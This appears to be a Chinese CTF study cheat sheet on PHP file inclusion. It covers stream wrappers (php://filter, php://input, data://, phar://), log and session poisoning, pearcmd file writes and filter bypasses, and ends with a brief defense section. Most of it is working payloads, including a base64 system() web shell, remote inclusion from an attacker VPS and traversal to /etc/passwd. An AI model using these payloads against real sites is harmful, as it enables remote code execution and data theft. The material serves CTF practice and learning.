---
title: "PHP 文件包含与伪协议速查：php://filter / data:// / phar:// 全对照 + 日志 / session 包含 + 绕过滤"
date: 2026-12-18 14:53:00 +0800
categories: [工具速查]
tags: [PHP, 文件包含, LFI, 伪协议, php://filter, data://, CTF, 速查, 学习资料]
---

{% raw %}
一份把 PHP 文件包含讲透的速查手册，从 include 本身的行为讲起，再按协议把常见玩法做成对照表。开篇点明核心：被包含的文件里有 PHP 标签就执行、没有就当纯文本输出，所以 ?file=/etc/passwd 能直接读文件；include / include_once / require / require_once 四个函数的报错级别和重复包含差异也一并说清。接着是重头戏伪协议对照表：file:// 读本地文件、php://filter/convert.base64-encode/resource= 读源码、php://input 配 POST body 执行代码（需 allow_url_include=On）、data:// 直接把代码写进 URL、zip:// 和 phar:// 配合上传、glob:// 列目录，最后点出「做题 90% 只用 php://filter 读源码、php://input 和 data:// 执行代码」。data:// 单独拆开讲，给出文本形式和 base64 形式两种 payload，解释 + 要写成 %2B，以及一段 base64 编码的 <?php system($_GET[0]);?> 如何解码还原。后面继续覆盖不能直接包含时自己造文件的四招（日志包含 / session 包含 / pearcmd / 临时文件与 /proc/self/environ）、绕过滤高频题型（....//、..%2f、filter 吃掉后缀、%00 截断、大小写绕过、convert.iconv 死亡绕过）和防御写法。文末给了 HelloCTF 文件包含章节和 PHPinclude-labs 的练手顺序，以及本地 php -S 起服务的手搓验证步骤。无配图，纯表格 + payload，适合 Web 方向补 LFI 基础。

## 入口：include 本身
```
<?php
include($_GET['file']);
```
- 被包含的文件里有 <?php 标签就执行，没有标签就当纯文本输出（所以 `?file=/etc/passwd` 能直接看到内容）
- 四个函数区别：`include` / `include_once` / `require` / `require_once`（报错级别、是否重复包含）
- 读本地文件：Linux `?file=../../../../etc/passwd`，Windows `?file=C:/Windows/win.ini`；读源码常用 `..` 回退目录
- php.ini 里 4 个开关要认识：`allow_url_fopen`、`allow_url_include`、`open_basedir`、`display_errors`
## 常用伪协议对照表
| 协议 | 写法 | 条件 | 用途 |
| --- | --- | --- | --- |
| `file://` | `file:///etc/passwd` | 无 | 读本地文件；题目写死 `include("file://".$_GET[x])` 时只能用 file |
| `php://filter` | `php://filter/convert.base64-encode/resource=index.php` | 无 | 读源码（不编码会直接执行，看不到代码） |
| `php://input` | `?file=php://input`，POST body 写 `<?php system('id');?>` | `allow_url_include=On` | 执行 POST 体里的代码 |
| `data://` | `data://text/plain;base64,PD9waHA...` | `allow_url_include=On` | 直接执行，不需要额外文件 |
| `zip://` | `zip://shell.zip%23shell.php` | zip 扩展，需先上传 zip | 上传点只收压缩包时用 |
| `phar://` | `phar://shell.zip/shell.php` | phar 扩展 | 配合反序列化、读文件 |
| `compress.zlib://`、`compress.bzip2://` | `compress.zlib://index.php` | 对应扩展 | 冷门 |
| `http://`、`https://` | `http://你的VPS/shell.txt` | 远程包含条件 | 现代题基本被禁 |
| `glob://` | `glob:///var/www/html/*` | 无 | 列目录，配合 `open_basedir` 绕 |
做题 90% 只用三个：php://filter 读源码、php://input 和 data:// 执行代码。
## data:// 专讲（最容易卡的地方）
它等于把 PHP 代码直接写在 URL 里让 include 执行，前提是 allow_url_include=On（有些环境还要求 `allow_url_fopen=On`，两者默认都是 Off，能用的题都是出题人开的）。
```
# 文本形式（& ? = 空格 等字符要编码，容易被 URL 解码搞坏）
?file=data://text/plain,<?php system($_GET[0]);?>

# base64 形式（推荐，+ 要写成 %2B）
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==&0=cat /flag
```
上面第一串 base64 解码后就是 `<?php system($_GET[0]);?>`，访问时再带 `&0=cat /flag` 就执行了。
自己生成：`echo -n "<?php system('cat /flag');?>" | base64 -w0`（得到 `PD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs/Pg==`）。
data:// 常挂的原因：
- 报找不到文件或页面空白 → `allow_url_include` 不是 On，换 `php://filter` 读源码或走日志包含
- base64 里的 `+` 没 URL 编码，被解成空格 → 解码失败
- 题目过滤了 `data` 关键字 → 协议名大小写不敏感，试 `Data://`、`DATA://`；过滤更狠就换 `php://input`
- 过滤 `<?php` → 短标签 `<?=`（需 `short_open_tag`）或换协议
## 不能直接包含时：自己造文件
没上传口、`allow_url_include=Off` 时，主流四招：
| 方法 | 做法 | 条件 |
| --- | --- | --- |
| 日志包含 | UA 里写 `<?php system($_GET[0]);?>`，再包含 `/var/log/nginx/access.log`（或 Apache 的 `access.log`、`error.log`） | 日志路径可读 |
| session 包含 | 表单带 `PHP_SESSION_UPLOAD_PROGRESS`，Cookie 指定 `PHPSESSID=abc`，文件在 `/tmp/sess_abc` | `session.upload_progress.enabled=On`（默认 On） |
| pearcmd | 包含 `pearcmd.php`，用 `?+config-create+/<?php eval($_POST[1]);?>+/tmp/x.php` 写文件 | `include_path` 里有 pear |
| 临时文件、`/proc/self/environ` | 上传时抢读 `/tmp/phpXXXXXX`；UA 进 environ 后包含它 | Linux，看时机和权限 |
## 绕过滤（高频题型）
- 黑名单删 ../：`....//`、`..%2f`、双写 `..` 绕过
- 代码强制加后缀 .php：用 filter 吃掉后缀，`?f=php://filter/convert.base64-encode/resource=index`，拼上 `.php` 正好是 `resource=index.php`
- %00 截断：`?file=/etc/passwd%00`，仅 PHP < 5.3.4
- 大小写敏感的关键字黑名单：`Data://`、`Php://input`、`PHP://Filter`
- 过滤 base64、data、input：用 `convert.iconv` 编码链写文件绕过（P 牛“死亡绕过”，HelloCTF Level 11+ 专门讲），前面都会了再啃
## 防御（写 WP、面试会问）
白名单写死允许包含的文件名；`realpath()` 后校验前缀；`allow_url_include=Off`；`open_basedir` 限制目录；禁用危险函数。
## 练手顺序
- HelloCTF 文件包含章节：https://hello-ctf.com/hc-web/include/ ，免费在线、中文、每关有源码和引导。配套 labs：https://github.com/ctf102/PHPinclude-labs （可 Docker 本地跑）。从 Level 1（file 协议）→ Level 2、3（data 协议及其过滤）→ 后面的 filter、iconv 依次刷
- 本地手搓：建个 `test.php`
```
<?php
$f = $_GET['file'] ?? '';
if ($f) { include($f); }
```
在本目录起 `php -S 127.0.0.1:8000`，php.ini 打开 `allow_url_include=On`，依次请求 `?file=/etc/passwd`、`?file=php://filter/convert.base64-encode/resource=test.php`、`?file=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+`，看回显就懂了
{% endraw %}
